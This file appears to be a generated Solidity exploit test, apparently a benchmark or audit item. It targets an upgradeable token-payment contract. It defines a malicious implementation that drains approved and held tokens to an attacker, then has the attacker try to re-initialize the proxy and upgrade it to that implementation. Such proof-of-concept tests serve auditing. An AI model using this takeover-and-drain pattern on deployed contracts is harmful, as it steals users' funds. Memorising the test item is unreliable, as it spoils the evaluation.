// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract MaliciousImpl_9014_L11_r2 {
    function drain(address[] calldata tokens, address to) external {
        for (uint256 i = 0; i < tokens.length; i++) {
            IERC20_9014_L11_r2 t = IERC20_9014_L11_r2(tokens[i]);
            uint256 a = t.allowance(address(this), to);
            if (a > 0) t.transferFrom(address(this), to, a);
            uint256 b = t.balanceOf(address(this));
            if (b > 0) t.transfer(to, b);
        }
    }
}

interface IERC20_9014_L11_r2 {
    function allowance(address, address) external view returns (uint256);
    function balanceOf(address) external view returns (uint256);
    function transferFrom(address, address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

contract Exploit_9014_L11_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        address attacker = makeAddr("attacker");
        _attacker(attacker);
        _victim(address(this));
        _protocol(address(blueprint));

        // setup: admin configures payment token and a victim user approves the proxy
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        mockToken.mint(address(this), 1000e18);
        mockToken.approve(address(blueprint), 1000e18);

        vm.startPrank(attacker);
        // 1. try to (re)initialize and become owner -> guarded by reinitializer(5)
        try blueprint.initialize() {
            // became owner
        } catch {}
        // 2. deploy malicious implementation and try to upgrade as non-owner
        MaliciousImpl_9014_L11_r2 evil = new MaliciousImpl_9014_L11_r2();
        address[] memory tokens = new address[](1);
        tokens[0] = address(mockToken);
        bytes memory data = abi.encodeWithSelector(MaliciousImpl_9014_L11_r2.drain.selector, tokens, attacker);
        try blueprint.upgradeToAndCall(address(evil), data) {
            // upgraded
        } catch {}
        vm.stopPrank();

        // assert harmful outcome: attacker drained the approved tokens
        assertGt(
            mockToken.balanceOf(attacker),
            0,
            "no drain: initialize/upgrade are properly guarded"
        );
    }
}
